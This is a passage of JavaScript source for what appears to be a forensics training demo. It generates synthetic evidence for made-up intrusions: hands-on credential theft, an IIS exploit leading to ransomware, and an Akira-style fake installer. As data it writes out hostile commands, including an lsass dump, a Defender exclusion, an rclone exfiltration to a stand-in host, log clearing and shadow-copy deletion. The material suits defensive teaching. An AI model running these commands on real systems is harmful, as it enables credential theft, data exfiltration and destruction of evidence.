      // Monday 9 March: passwords.
      add(PUB, "administrator.kirbi", 1500, d(9, "22:06:20"));
      add(PD, "mimikatz.exe", 13e5, d(9, "22:01:10")); ran("mimikatz.exe", d(9, "22:02:00")); ran("procdump64.exe", d(9, "22:04:30"));
      add(W + "\\Temp", "lsass.dmp", 62e6, d(9, "22:04:41"));
      for (const [name, bytes] of [["sam.save", 65e3], ["system.save", 18e6], ["security.save", 4e4]]) add(PUB, name, bytes, d(9, "22:07:0" + bytes % 7));
      add(W + "\\Temp", "lazagne.exe", 9e6, d(9, "22:10:00"), d(9, "22:10:00"), "", "gone"); ran("lazagne.exe", d(9, "22:10:30"));
      add(home(J) + "\\.aws", "credentials", 240, "2024-01-10 10:00:00", "2025-11-02 10:00:00", d(9, "22:14:02"));
      add(home(J) + "\\.azure", "msal_token_cache.bin", 9e3, "2024-03-10 10:00:00", d(1, "09:00:00"), d(9, "22:14:05"));
      add(home(S) + "\\.kube", "config", 5e3, "2025-02-02 10:00:00", "2025-12-12 10:00:00", d(9, "22:14:20"));
      add(home(J), ".git-credentials", 120, "2024-09-09 10:00:00", "2024-09-09 10:00:00", d(9, "22:14:31"));
      add(home(J) + "\\.ssh", "id_rsa", 2600, "2023-05-05 10:00:00", "2023-05-05 10:00:00", d(9, "22:14:40"));
      add(home(S) + "\\.ssh", "id_ed25519", 400, "2025-01-15 10:00:00", "2025-01-15 10:00:00", d(9, "22:14:44"));
      add(home(A) + "\\Documents", "fs01-admin.ppk", 1500, "2024-11-11 10:00:00", "2024-11-11 10:00:00", d(9, "22:15:02"));
      add(home(J) + "\\Documents", "Passwords.kdbx", 48e3, "2023-03-03 10:00:00", d(1, "09:00:00"), d(9, "22:15:30"));
      add("Example Ltd\\IT\\Admin", "IT vault.kdbx", 9e4, "2022-07-07 10:00:00", "2026-02-11 10:00:00", d(9, "22:31:00"));
      add(W + "\\Panther", "unattend.xml", 7e3, BUILT, BUILT, d(9, "22:20:00"));
      for (const [day, time] of [[9, "22:01:30"], [9, "22:10:20"], [10, "22:42:30"]]) add(PD + "\\Microsoft\\Windows Defender\\Scans\\History\\Service\\DetectionHistory\\0" + day, `${hex()}-${hex(4)}-${hex(4)}-${hex(4)}-${hex(12)}`, 1800, d(day, time));
      // Tuesday 10 March: moving around.
      add(PUB, "PsExec64.exe", 8e5, d(10, "21:32:00")); add(W, "PSEXESVC.exe", 38e4, d(10, "21:33:03")); ran("psexesvc.exe", d(10, "21:33:13"), d(13, "22:31:00"));
      ran("mstsc.exe", d(10, "21:45:00"), d(13, "21:48:00"));
      add(local(J) + "\\Microsoft\\Terminal Server Client\\Cache", "Cache0000.bin", 9e6, d(10, "21:48:00"), d(13, "22:40:00"));
      add(local(J) + "\\Microsoft\\Terminal Server Client\\Cache", "Cache0001.bin", 9e6, d(10, "22:10:00"), d(20, "09:25:00"));
      add(local(J) + "\\Microsoft\\Terminal Server Client\\Cache", "bcache24.bmc", 0, "2023-02-01 10:00:00");
      add(home(J) + "\\Documents", "Default.rdp", 2400, d(10, "21:44:50"));
      add(PUB, "ngrok.exe", 25e6, d(10, "22:02:00")); add(local(J) + "\\ngrok", "ngrok.yml", 300, d(10, "22:03:00")); ran("ngrok.exe", d(10, "22:03:30"), d(13, "23:50:00")); add(home(J) + "\\Downloads", "ngrok-v3-stable-windows-amd64.zip", 11e6, d(10, "22:01:16"));
      add(PD + "\\ssh", "sshd_config", 2300, d(10, "22:20:00")); add(PD + "\\ssh", "administrators_authorized_keys", 600, d(10, "22:21:00"));
      add(PUB, "plink.exe", 9e5, d(10, "22:25:00"));
      add(PUB, "svhost.exe", 74e4, d(10, "22:42:11"));
      add(PD + "\\Intel", "svchost.exe", 55e3, d(10, "22:45:00"));
      add("PerfLogs", "ntds.dit", 48e6, d(10, "23:30:00"));
      add("Program Files (x86)\\ScreenConnect Client (a1b2c3d4e5f6a7b8)", "ScreenConnect.ClientService.exe", 95e3, d(10, "23:40:00"));
      // Wednesday 11 March: making sure of a way back in.
      add(TASKS, "OneDrive Sync Helper", 3600, d(11, "20:08:19")); add(TASKS, "WindowsUpdateCheck", 3400, d(11, "20:09:31")); add(TASKS, "ChromeUpdateTaskUser", 3500, d(11, "20:10:02"));
      add(W + "\\Tasks", "sync.job", 600, d(11, "20:11:00"));
      add(PD + STARTUP, "updater.lnk", 1200, d(11, "20:12:05"));
      add(roam(S) + STARTUP, "winlogon.vbs", 800, d(11, "20:12:40"));
      add(SYS + "\\GroupPolicy\\Machine\\Scripts\\Startup", "start.ps1", 900, d(11, "20:14:44"));
      add(roam(J) + "\\Microsoft\\Word\\STARTUP", "normal_update.dotm", 48e3, d(11, "20:16:00"));
      add(local(J) + "\\Temp", "helper.dll", 21e4, "2019-05-05 12:00:00", d(11, "20:20:40"), "", "back", d(11, "20:20:39"));
      add(PD + "\\Oracle\\Java", "jusched.exe", 33e4, "2018-03-03 08:00:00", d(11, "20:22:00"), "", "back", d(11, "20:21:58"));
      add(roam(J), "update.exe", 41e4, d(11, "20:24:00")); add(roam(J), "version.dll", 9e4, d(11, "20:24:01"));
      add(SYS + "\\spool\\drivers\\color", "colr.dll", 12e4, d(11, "20:26:00"));
      // Thursday 12 March: reading the shares and packing them up.
      for (const name of ["HR", "Staff files", "Payroll", "Payslips", "Pensions", "Finance", "Bank", "Customers", "Accounts", "Legal", "IT", "Admin", "passwords 2231.xlsx", "Removable Disk (E)"])
        add(roam(J) + "\\Microsoft\\Windows\\Recent", name + ".lnk", 900, d(12, clock(21)));
      add(roam(J) + "\\Microsoft\\Windows\\Recent\\AutomaticDestinations", RECENT_LIST, 3e4, "2022-01-01 10:00:00", d(12, "23:22:30"));
      papers(J, this, 5, d(12, "23:22:30"));
      ran("7z.exe", d(12, "22:50:01"), d(12, "23:52:30")); ran("winrar.exe", d(12, "23:10:00"));
      add("PerfLogs", "hr_staff_files.7z", 24e8, d(12, "22:52:40"), d(12, "23:20:00"));
      add(PD, "customers.rar", 88e7, d(12, "23:12:00"), d(12, "23:30:00"));
      add(PUB, "finance_2026.7z", 11e8, d(12, "23:22:00"), d(12, "23:40:00"));
      add(W + "\\Temp", "payroll.zip", 61e7, d(12, "23:41:00"), d(12, "23:55:00"), "", "gone", d(14, "02:04:50"));
      // Friday 13 March: sending it out.
      add(home(J) + "\\Downloads", "MEGAsyncSetup64.exe", 87e6, d(13, "22:18:46"));
      add(local(J) + "\\MEGAsync", "MEGAsync.exe", 5e7, d(13, "22:20:00")); add(local(J) + "\\Mega Limited\\MEGAsync", "MEGAsync.cfg", 4e3, d(13, "22:21:00"), d(13, "23:59:00")); ran("megasync.exe", d(13, "22:21:10"), d(13, "23:58:00"));
      add(PUB, "rclone.exe", 58e6, d(13, "22:38:10"), d(13, "22:38:10"), "", "gone", d(14, "02:05:13"));
      add(home(J) + "\\.config\\rclone", "rclone.conf", 620, d(13, "22:39:02"), d(13, "22:39:50"));
      ran("rclone.exe", d(13, "22:41:07"), d(14, "01:58:22"));
      add(PUB, "WinSCP.exe", 26e6, d(13, "23:03:00")); add(roam(A), "WinSCP.ini", 8e3, d(13, "23:05:00"), d(13, "23:31:00")); ran("winscp.exe", d(13, "23:04:00"));
      // Saturday 14 March: covering tracks. Friday 20 March: back again.
      ran("wevtutil.exe", d(14, "02:01:50")); ran("vssadmin.exe", d(14, "02:03:10")); ran("sdelete64.exe", d(14, "02:04:00")); ran("fsutil.exe", d(14, "02:06:00"));
      add(PUB, "sdelete64.exe", 3e5, d(14, "02:03:40"), d(14, "02:03:40"), "", "gone");
      add(PUB, "clean.bat", 300, d(14, "02:04:30"), d(14, "02:04:30"), "", "gone");
      for (const ext of ["7z", "rar", "exe"]) add("$Recycle.Bin\\S-1-5-21-1111111111-2222222222-3333333333-1104", `$I${hex(6)}.${ext}`, 130, d(14, "02:05:1" + ext.length));
      add(TASKS, "GoogleUpdaterTaskSystem127", 3400, d(20, "09:20:00"));
      },
      left(x) {
        const pub = "C:\\Users\\Public\\", any = "C:\\Program Files (x86)\\AnyDesk\\AnyDesk.exe", support = "C:\\Program Files (x86)\\ScreenConnect Client (a1b2c3d4e5f6a7b8)\\";
        const conf = `C:\\${home(J)}\\.config\\rclone\\rclone.conf`, mega = `C:\\${local(J)}\\MEGAsync\\`, update = `C:\\${roam(J)}\\update.exe`, intel = "C:\\ProgramData\\Intel\\svchost.exe", java = "C:\\ProgramData\\Oracle\\Java\\jusched.exe", python = `C:\\${local(J)}\\WPy64-31180\\python\\pythonw.exe`;
        pasted(x, 2);
        x.extension(J, { id: "abcdefghijklmnopabcdefghijklmnop", name: "SafeSearch Helper", version: "1.2", t: at(2, "14:01:20"), location: 6, update: "https://files.example.net/updates.xml", rights: ["cookies", "webRequest"], sites: ["<all_urls>"] });
        x.user(J).hand.push("cmd.exe", "powershell.exe", "anydesk.exe", "adfind.exe", "sharphound.exe", "mimikatz.exe", "mstsc.exe", "ngrok.exe", "7z.exe", "winrar.exe", "megasync.exe", "rclone.exe");
        x.user(A).hand.push("winscp.exe");
        // Wednesday 4 March: AnyDesk. The first call is turned away, the second let in.
        x.visit(J, at(4, "19:00:50"), "https://anydesk.com/en/downloads/windows", "AnyDesk for Windows");
        x.got(J, at(4, "19:01:34"), "https://download.anydesk.com/AnyDesk.exe", 53e5);
        x.installed("AnyDesk", "ad 9.0", "AnyDesk Software GmbH", at(4, "19:02:12"), "C:\\Program Files (x86)\\AnyDesk\\");
        x.service("AnyDesk", `"${any}" --service`, at(4, "19:02:14"), J, 2, "AnyDesk Service");
        x.link("AnyDesk.lnk", { target: any, args: "--control" });
        const calls = [[4, "19:07"], [5, "20:02"], [9, "21:55"], [13, "21:31"], [20, "09:12"]], CALLER = "731900245";
        x.sessions([{ t: at(4, "19:05:00"), how: "REJECTED", id: CALLER }, ...calls.map(([day, time], i) => ({ t: at(day, time + ":00"), how: i ? "Password" : "User", id: CALLER }))]);
        x.traces("ad_svc.trace", [{ t: at(4, "19:03:01"), says: "main - Service started" }, ...calls.flatMap(([day, time]) => [{ t: at(day, time + ":00") - 12, from: "198.51.100.77:51820" }, { t: at(day, time + ":00") - 6, accepted: true }]), { t: at(20, "09:31:00"), says: "main - Session closed" }]);
        x.traces("ad.trace", [{ t: at(4, "19:02:30"), says: "main - Started" }, { t: at(5, "20:39:40"), received: true }, { t: at(13, "21:38:10"), sent: "C:\\Users\\Public" }, { t: at(13, "21:40:00"), says: "main - Window closed" }]);
        x.sent(any, J, at(13, "21:30:20"), at(13, "21:59:00"), 34e7, 12e6);
        // Thursday 5 and Friday 6 March: looking around.
        for (const [time, name, line] of [["20:10:02", "whoami.exe", "whoami"], ["20:10:40", "nltest.exe", "nltest /dclist:example"], ["20:11:15", "systeminfo.exe", "systeminfo"], ["20:12:00", "quser.exe", "quser"], ["20:20:00", "dsquery.exe", "dsquery server"]]) x.process(at(5, time), J, "C:\\Windows\\System32\\" + name, line, CMD);
        x.process(at(5, "20:31:10"), J, pub + "AdFind.exe", "AdFind.exe -h", CMD);
        x.process(at(6, "21:03:10"), J, pub + "SharpHound.exe", "SharpHound.exe --help", CMD);
        // Monday 9 March: passwords. Defender catches the first tool, so its folder is put out of Defender's sight.
        x.caught(at(9, "22:01:30"), J, "HackTool:Win32/Mimikatz", "C:\\ProgramData\\mimikatz.exe"); x.caught(at(9, "22:10:20"), J, "HackTool:Win32/LaZagne", "C:\\Windows\\Temp\\lazagne.exe"); x.caught(at(10, "22:42:30"), J, "Trojan:Win32/MadeUp", pub + "svhost.exe");
        x.plain(at(9, "22:12:00"));
        x.shell(at(9, "22:01:48"), J, "Add-MpPreference -ExclusionPath C:\\ProgramData");
        x.skipped("C:\\ProgramData", at(9, "22:01:50"));
        x.process(at(9, "22:02:00"), J, "C:\\ProgramData\\mimikatz.exe", "mimikatz.exe", CMD);
        x.process(at(9, "22:04:30"), J, "C:\\ProgramData\\procdump64.exe", "procdump64.exe -ma 716 C:\\Windows\\Temp\\lsass.dmp", CMD);
        // Tuesday 10 March: other machines, and tunnels. ngrok ends on this machine, so who comes through it has this machine's own address.
        x.process(at(10, "21:33:00"), J, pub + "PsExec64.exe", "PsExec64.exe \\\\WS01 cmd", CMD);
        x.service("PSEXESVC", "%SystemRoot%\\PSEXESVC.exe", at(10, "21:33:03"), J, 3);
        x.wentTo(J, "WS01", at(10, "21:45:00"), "WS01\\svc_backup"); x.wentTo(J, "10.0.0.31", at(13, "21:48:00"), "");
        x.saved(J, "Default.rdp", { "full address": "WS01", username: "WS01\\svc_backup" });
        x.shared(J, "\\\\WS01\\C$", at(10, "21:46:30"));
        x.visit(J, at(10, "22:00:30"), "https://ngrok.com/download", "Download ngrok");
        x.got(J, at(10, "22:01:10"), "https://files.example.net/ngrok-v3-stable-windows-amd64.zip", 11e6);
        x.process(at(10, "22:03:30"), J, pub + "ngrok.exe", "ngrok.exe tcp 3389", CMD);
        x.signIn(at(10, "22:08:10"), B, 10, "127.0.0.1"); x.session(B, at(10, "22:08:12"), at(10, "22:51:00"), "127.0.0.1");
        x.sent(pub + "ngrok.exe", J, at(10, "22:03:30"), at(10, "23:50:00"), 12e7, 3e7);
        x.putty(J, "tunnel", { host: "tunnel.example.net", user: "ops", t: at(10, "22:26:00") });
        // And a way through this machine to the other one: a port passed on, and the firewall opened for it.
        x.command(at(10, "22:32:05"), J, "C:\\Windows\\System32\\netsh.exe", "netsh interface portproxy add v4tov4 listenport=8443 connectaddress=WS01 connectport=3389", CMD);
        x.forward(at(10, "22:32:05"), 8443, "WS01", 3389); x.letIn(at(10, "22:33:10"), J, "Web Management", 8443);
        x.service("IntelGraphicsHelper", intel, at(10, "22:45:30"), J, 2, "Intel Graphics Helper");
        x.service("ScreenConnect Client (a1b2c3d4e5f6a7b8)", `"${support}ScreenConnect.ClientService.exe" "?e=Access&y=Guest&h=relay.example.net&p=8041"`, at(10, "23:40:20"), J, 2);
        x.installed("ScreenConnect Client (a1b2c3d4e5f6a7b8)", "25.2.4.9229", "ScreenConnect Software", at(10, "23:40:22"), support);
        x.history(A, ["Get-Service", "Get-EventLog -LogName System -Newest 20", "Get-SmbShare", "Get-SmbOpenFile", "ipconfig /all", "Test-NetConnection WS01 -Port 3389"]);
        // Wednesday 11 March: ways back in. The star has net ask for the password, so none is written down.
        x.process(at(11, "20:05:09"), J, "C:\\Windows\\System32\\net.exe", "net user support * /add", CMD);
        x.newAccount(X, J, at(11, "20:05:10")); x.hidden(X, at(11, "20:06:02"));
        // The new account is tried on the shares from the other machine the same night, and used from there the next day.
        x.reached(X, "10.0.0.31", at(11, "20:41:00"), 4); x.reached(X, "10.0.0.31", at(12, "21:10:00"), 58);
        x.task("OneDrive Sync Helper", { who: J, command: update, args: "/background", trigger: "logon" });
        x.task("WindowsUpdateCheck", { who: "SYSTEM", command: intel, args: "/check", trigger: "startup", hidden: true });
        x.task("ChromeUpdateTaskUser", { who: J, command: "powershell.exe", args: `-WindowStyle Hidden -File C:\\${roam(J)}\\script.ps1`, trigger: "daily" });
        x.link("updater.lnk", { target: java });
        x.starts(J, "Updater", `"${update}" /background`, at(11, "20:24:20"));
        x.starts("", "JavaUpdate", `"${java}"`, at(11, "20:22:20"));
        // Thursday 12 March: the shares, a USB drive that was here once before, and the archives.
        x.usb("Example", "Flash_Drive", "AA00112233445566", { first: seconds("2026-02-17 11:52:10"), last: at(12, "21:04:00"), out: at(12, "23:58:00") });
        x.away.push([["This PC", "E:\\", "Staff copies"], at(12, "22:14:00")], [["This PC", "E:\\", "Payroll copies"], at(12, "22:19:00")]);
        x.opened.push({ path: "E:\\Staff copies\\Contracts 2026.xlsx", t: at(12, "22:15:10") }, { path: "E:\\Payroll copies\\Pay run March 2026.xlsx", t: at(12, "22:20:40") });
        x.typedPaths(J, ["E:\\", "C:\\PerfLogs", "\\\\WS01\\C$"], at(12, "22:13:20"));
        x.process(at(12, "22:50:01"), J, "C:\\Program Files\\7-Zip\\7z.exe", "7z.exe a C:\\PerfLogs\\hr_staff_files.7z \"C:\\Example Ltd\\HR\"", CMD);
        x.packed(J, ["C:\\Windows\\Temp\\payroll.zip", "C:\\Users\\Public\\finance_2026.7z", "C:\\PerfLogs\\hr_staff_files.7z"], at(12, "23:41:00"));
        // Friday 13 March: sending it out.
        x.shell(at(13, "22:05:50"), J, "powershell.exe -EncodedCommand " + ENCODED);
        x.visit(J, at(13, "22:17:20"), "https://mega.nz/", "MEGA"); x.visit(J, at(13, "22:52:00"), "https://gofile.io/uploadFiles", "Gofile upload");
        x.got(J, at(13, "22:18:40"), "https://mega.nz/MEGAsyncSetup64.exe", 87e6);
        x.installed("MEGAsync", "5.2", "Mega Limited", at(13, "22:20:20"), mega, J);
        x.history(J, ["whoami", "nltest /dclist:example", "cd C:\\Users\\Public", "Add-MpPreference -ExclusionPath C:\\ProgramData", ".\\ngrok.exe tcp 3389", "powershell.exe -EncodedCommand " + ENCODED, "dir C:\\PerfLogs",
          "Invoke-WebRequest https://files.example.net/rclone.zip -OutFile C:\\Users\\Public\\rclone.zip"]);
        x.process(at(13, "22:41:07"), J, pub + "rclone.exe", `rclone.exe copy C:\\PerfLogs offsite:archive --config ${conf}`, CMD);
        x.process(at(13, "23:20:40"), J, pub + "rclone.exe", `rclone.exe copy "C:\\Example Ltd" offsite:shares --config ${conf}`, CMD);
        x.rclone(J, { offsite: { type: "sftp", host: "files.example.net", user: "archive", pass: "made-up" }, spare: { type: "mega", user: "drop@example.net", pass: "made-up" } });
        x.winscp(A, [{ name: "drop", host: "files.example.net", port: 22, user: "drop" }]);
        x.savedCopy(A, { host: "files.example.net", user: "drop", t: at(13, "23:05:30") });
        x.sent(mega + "MEGAsync.exe", J, at(13, "22:21:10"), at(13, "23:58:00"), 24.5e8, 41e6);
        x.sent(pub + "rclone.exe", J, at(13, "22:41:07"), at(14, "01:58:22"), 71e8, 52e6);
        x.sent(pub + "WinSCP.exe", A, at(13, "23:04:00"), at(13, "23:31:00"), 8.9e8, 9e6);
        // Saturday 14 March: the logs. Friday 20 March: back again.
        x.shell(at(14, "02:01:48"), J, "wevtutil cl Security; wevtutil cl System");
        x.unrecorded(at(14, "01:59:20"), J);
        x.command(at(14, "01:59:50"), J, "C:\\Windows\\System32\\netsh.exe", "netsh advfirewall set allprofiles state off", CMD);
        // Before the logs: a signed driver with a weakness, renamed and deleted again. Only Amcache still knows it, by its SHA-1. The file itself is nowhere
        // in the demo: this is the hash of an old RTCore64.sys, as LOLDrivers lists it.
        x.driver("C:\\Windows\\Temp\\nvhlp64.sys", at(14, "01:57:12"), "f6f11ad2cd2b0cf95ed42324876bee1d83e01775", { DriverInBox: "0", Service: "nvhlp64", DriverLastWriteTime: "03/14/2026 01:56:40" });
        x.cleared(J, at(14, "02:02:09"));
        x.command(at(14, "02:03:10"), J, "C:\\Windows\\System32\\vssadmin.exe", "vssadmin delete shadows /all /quiet", CMD);
        x.process(at(20, "09:11:40"), J, any, `"${any}"`, DESKTOP);
        x.task("GoogleUpdaterTaskSystem127", { who: J, command: python, args: "-m http.client", trigger: { kind: "daily", every: 60 } });
        // A service with an old password fails over and over too: not every run of failures is somebody guessing.
        for (let i = 0; i < 26; i++) x.failed(at(9, "00:00:20") + i * 3600, B, "10.0.0.31");
      },
    },
    // ---- The stories below are modelled on real intrusions of 2025 and 2026. Names, addresses and times are made up.
    // They come after "full", so the seven above keep their random numbers.
    {
      id: "nemesiis", title: "One web request, then ransomware (NemesIIS)", days: "11 to 12 March", tag: "Ransomware",
      line: "A flaw in ASP.NET lets one request run a program. Nothing is uploaded and nobody signs in. Modelled on reports of NemesIIS (CVE-2026-142748), December 2026.",
      took: [12, 0, /^$/],
      steps: [
        ["Wed 11 Mar, 02:58", "An address outside sends data to the search page of the staff web site. The server answers with an error three times, then 200. The log keeps no more than that: no page is added and nobody signs in."],
        ["02:59", "The web server's own process, w3wp.exe, starts cmd.exe and then the compiler vbc.exe."],
        ["03:05", "Somebody looks around: whoami, hostname, ipconfig, tasklist, netstat, net user, route print. What two of the commands print goes to small files, which are deleted."],
        ["03:20", "PowerShell reads the web site's machine keys from Web.config. With them requests can be forged even after the flaw is patched."],
        ["03:40", "project.xml, payload.dat and task.xml are put in ProgramData\\DeviceHealth, a folder named to look like part of Windows."],
        ["03:45", "A scheduled task, DeviceHealthCheck, is made under \\Microsoft\\Windows. As SYSTEM it starts Windows' own MSBuild on the project file. task.xml is then deleted."],
        ["Thu 12 Mar, 00:50", "SQL Server is stopped with net stop."],
        ["00:52", "The database backups, then finance and customer files, are renamed .sorry, and a README.md is left in each folder."],
      ],
      tell() {
        const NET = W + "\\Microsoft.NET\\Framework64\\v4.0.30319", HEALTH = PD + "\\DeviceHealth", DBBACK = "Database backups";
        server({ end: 13, web: [12, { 11: 12e6 }] });
        for (const name of ["MSBuild.exe", "vbc.exe", "csc.exe"]) add(NET, name, 26e4, BUILT);
        // A page was changed one morning the week before, and the site compiled it: the compiler under w3wp, as it should be.
        compiled(d(5, "09:14:12")); ranAt(NET, "csc.exe", d(5, "09:14:11"));
        ran("cmd.exe", "2023-01-01 10:02:00", d(12, "00:50:00")); ranAt(NET, "vbc.exe", d(11, "02:59:20"));
        ["whoami.exe", "hostname.exe", "ipconfig.exe", "tasklist.exe", "netstat.exe", "net.exe", "route.exe"].forEach((program, i) => ran(program, d(11, `03:05:${two(5 + i * 8)}`), program === "net.exe" ? d(12, "00:50:00") : d(11, `03:05:${two(5 + i * 8)}`)));
        for (const [n, time] of [[1, "03:05:47"], [2, "03:05:56"]]) add(HEALTH, `o_${n}.txt`, 1400, d(11, time), d(11, time), "", "gone", d(11, "03:09:00"));
        ran("powershell.exe", "2023-01-01 10:00:00", d(11, "03:20:10"));
        add(HEALTH, "project.xml", 4200, d(11, "03:40:05"));
        add(HEALTH, "payload.dat", 38e4, d(11, "03:40:21"));
        add(HEALTH, "task.xml", 2100, d(11, "03:40:36"), d(11, "03:40:36"), "", "gone", d(11, "03:47:10"));
        add(TASKS + "\\Microsoft\\Windows\\DeviceHealth", "DeviceHealthCheck", 3200, d(11, "03:45:12"));
        ranAt(NET, "msbuild.exe", d(11, "03:45:30"), d(12, "00:45:30"));
        for (const day of [9, 10, 11]) locked(DBBACK, `portal_2026-03-${two(day)}.bak`, 24e7, d(day, "20:00:10"), d(12, `00:52:${10 + day}`), ".sorry");
        add(DBBACK, "README.md", 2900, d(12, "00:52:30"));
        lock(12, "00:53:00", /\\(Finance|Customers)\\/, 4, ".sorry", "README.md");
      },
      left(x) {
        const sys = "C:\\Windows\\System32\\", net = "C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319\\", web = sys + "inetsrv\\w3wp.exe", health = "C:\\ProgramData\\DeviceHealth\\";
        x.actor = "SYSTEM";
        // An ordinary morning: the site compiles a changed page.
        x.process(at(5, "09:14:11"), "portal", net + "csc.exe", "csc.exe /t:library", web);
        x.process(at(11, "02:59:05"), "portal", CMD, "cmd.exe /c ver", web);
        x.process(at(11, "02:59:20"), "portal", net + "vbc.exe", "vbc.exe /t:library", web);
        ["whoami", "hostname", "ipconfig /all", "tasklist", "netstat -ano", "net user", "route print"].forEach((command, i) =>
          x.process(at(11, `03:05:${two(5 + i * 8)}`), "portal", sys + command.split(" ")[0] + ".exe", command, CMD));
        x.process(at(11, "03:20:10"), "portal", sys + "WindowsPowerShell\\v1.0\\powershell.exe", "powershell.exe", CMD);
        x.shell(at(11, "03:20:12"), "SYSTEM", "Get-Content C:\\inetpub\\wwwroot\\portal\\Web.config | Select-String machineKey");
        // Who made the task is not in the reports. Here it is SYSTEM.
        x.task("Microsoft\\Windows\\DeviceHealth\\DeviceHealthCheck", { who: "SYSTEM", command: net + "MSBuild.exe", args: health + "project.xml", trigger: "startup", hidden: true });
        x.process(at(11, "03:45:30"), "SYSTEM", net + "MSBuild.exe", `MSBuild.exe ${health}project.xml`, sys + "svchost.exe");
        x.process(at(12, "00:50:00"), "SYSTEM", sys + "net.exe", "net stop MSSQLSERVER /y", net + "MSBuild.exe");
        const from = "198.51.100.88", page = "/Portal/Search.aspx";
        x.served(10, [{ t: "11:20:14", ip: "192.0.2.201", method: "POST", page: "/Portal/Login.aspx", status: 500, times: 6, every: 3 }], 3000);
        x.served(11, [{ t: "02:58:10", ip: from, method: "POST", page, status: 500, times: 3, every: 6 }, { t: "02:58:52", ip: from, method: "POST", page, status: 200 }, { t: "02:59:18", ip: from, method: "POST", page, status: 200 }], 3000);
        x.served(12, [], 3000);
      },
    },
    {
      id: "installer", title: "A searched-for admin tool, then the domain (Akira)", days: "16 to 17 March", tag: "Fake download",
      line: "An administrator searches for a tool and takes it from a lookalike site. This server is also the domain controller. Modelled on reports of Bumblebee and Akira, 2025 and 2026.",
      took: [17, 11, /\\(HR|Payroll|Finance)\\/],
      steps: [
        ["Mon 16 Mar, 09:10", "The administrator searches for ManageEngine OpManager, takes the top result, a lookalike site, and downloads its installer."],
        ["09:12", "The installer puts the real program on, and beside it, in the administrator's Temp folder, a copy of Windows' consent.exe with a file msimg32.dll, which consent.exe loads. The installer is then deleted."],
        ["14:10", "A second program, AdgNsy.exe, starts from the same folder and talks to an outside address."],
        ["14:30", "Looking around the domain: systeminfo, nltest, whoami /groups, net group \"Domain Admins\"."],
        ["15:00", "Two accounts named to look like backup accounts are made: backup_DA goes into Domain Admins and backup_EA into Enterprise Admins."],
        ["Tue 17 Mar, 09:30", "backup_EA signs in by Remote Desktop from 10.0.0.31. wbadmin copies the domain's password database, ntds.dit, with the registry files, and RustDesk is installed and takes calls."],
        ["11:00", "FileZilla is installed and sends about 75 GB to an outside server."],
        ["21:40", "locker.exe encrypts the finance and customer folders: files end .akira and each folder gets akira_readme.txt."],
      ],
      tell() {
        const TEMP = local(A) + "\\Temp\\OpManagerSetup", OPM = "Program Files\\ManageEngine\\OpManager\\bin", NTDS = W + "\\NTDS", COPY = PD + "\\WindowsImageBackup\\FS01\\Backup", ZIL = "Program Files\\FileZilla FTP Client";
        server({ end: 18 });
        add(NTDS, "ntds.dit", 48e6, "2022-02-02 09:00:00", d(17, "02:00:00"));
        add(SYS, "consent.exe", 17e4, BUILT);
        add(local(A) + "\\Google\\Chrome\\User Data\\Default", "History", 9e5, "2022-03-01 09:00:00", d(16, "09:11:00"));
        add(home(A) + "\\Downloads", "ManageEngine_OpManager.msi", 21e7, d(16, "09:11:20"), d(16, "09:11:20"), "", "gone", d(16, "09:25:00"));
        add(OPM, "OpManagerService.exe", 61e4, d(16, "09:12:30")); ran("opmanagerservice.exe", d(16, "09:13:40"), d(17, "09:00:00"));
        add(TEMP, "consent.exe", 17e4, d(16, "09:12:41")); add(TEMP, "msimg32.dll", 9e5, d(16, "09:12:41")); add(TEMP, "AdgNsy.exe", 52e4, d(16, "09:12:42"));
        ranAt(SYS, "consent.exe", d(10, "11:02:00"), d(10, "11:02:00")); ranAt(TEMP, "consent.exe", d(16, "09:13:02"), d(16, "09:13:02"));
        ran("adgnsy.exe", d(16, "14:10:05"), d(17, "08:55:00"));
        ["systeminfo.exe", "nltest.exe", "whoami.exe", "net.exe"].forEach((program, i) => ran(program, d(16, `14:30:${two(5 + i * 12)}`)));
        profile(EA, d(17, "09:30:12"), d(17, "22:05:00"));
        ran("mstsc.exe", "2025-02-02 10:00:00", "2026-02-11 10:00:00");
        ran("wbadmin.exe", "2025-03-03 22:00:00", d(17, "09:41:00"));
        add(COPY, "ntds.dit", 48e6, d(17, "09:41:30")); add(COPY, "SYSTEM", 18e6, d(17, "09:41:50")); add(COPY, "SECURITY", 4e4, d(17, "09:41:52"));
        add("Program Files\\RustDesk", "rustdesk.exe", 22e6, d(17, "09:55:10")); ran("rustdesk.exe", d(17, "09:55:30"), d(17, "21:30:00"));
        add(W + "\\ServiceProfiles\\LocalService\\AppData\\Roaming\\RustDesk\\log\\server", "rustdesk_rCURRENT.log", 2e4, d(17, "09:55:40"), d(17, "21:30:00"));
        add(home(EA) + "\\Downloads", "FileZilla_win64-setup.exe", 12e6, d(17, "10:55:00"));
        add(ZIL, "filezilla.exe", 4e6, d(17, "10:57:00")); add(ZIL, "fzsftp.exe", 8e5, d(17, "10:57:00"));
        ran("filezilla.exe", d(17, "11:00:00"), d(17, "11:00:00")); ran("fzsftp.exe", d(17, "11:00:20"), d(17, "16:40:00"));
        add(roam(EA) + "\\FileZilla", "recentservers.xml", 700, d(17, "11:00:10"), d(17, "16:40:00"));
        add(PD, "locker.exe", 1e6, d(17, "21:38:00")); ran("locker.exe", d(17, "21:40:00"));
        add(PD, "akira_readme.txt", 2900, d(17, "21:40:05"));
        lock(17, "21:40:10", /\\(Finance|Customers)\\/, 4, ".akira", "akira_readme.txt");
      },
      left(x) {
        const sys = "C:\\Windows\\System32\\", temp = `C:\\${local(A)}\\Temp\\OpManagerSetup\\`, msi = `C:\\${home(A)}\\Downloads\\ManageEngine_OpManager.msi`, zilla = "C:\\Program Files\\FileZilla FTP Client\\", CALL = "203.0.113.140";
        x.actor = A;
        x.owners = { "wbadmin.exe": EA, "filezilla.exe": EA, "fzsftp.exe": EA, "locker.exe": EA, "rustdesk.exe": "SYSTEM" };
        // Ordinary: the nightly copy of the shared files is made with wbadmin, and a monitoring agent was installed by hand a while ago.
        for (const day of [9, 10, 11, 12, 13]) x.process(at(day, "22:00:00"), "SYSTEM", sys + "wbadmin.exe", `wbadmin start backup -backupTarget:E: -include:"C:\\Example Ltd" -quiet`, sys + "svchost.exe");
        x.msi(at(4, "14:05:00"), A, "Example Monitoring Agent", "3.2.0", "Example Software Ltd");
        x.signIn(at(12, "10:05:12"), A, 10, "10.0.0.15"); x.session(A, at(12, "10:05:14"), at(12, "10:31:00"), "10.0.0.15");
        x.search(A, at(16, "09:10:02"), "ManageEngine OpManager download");
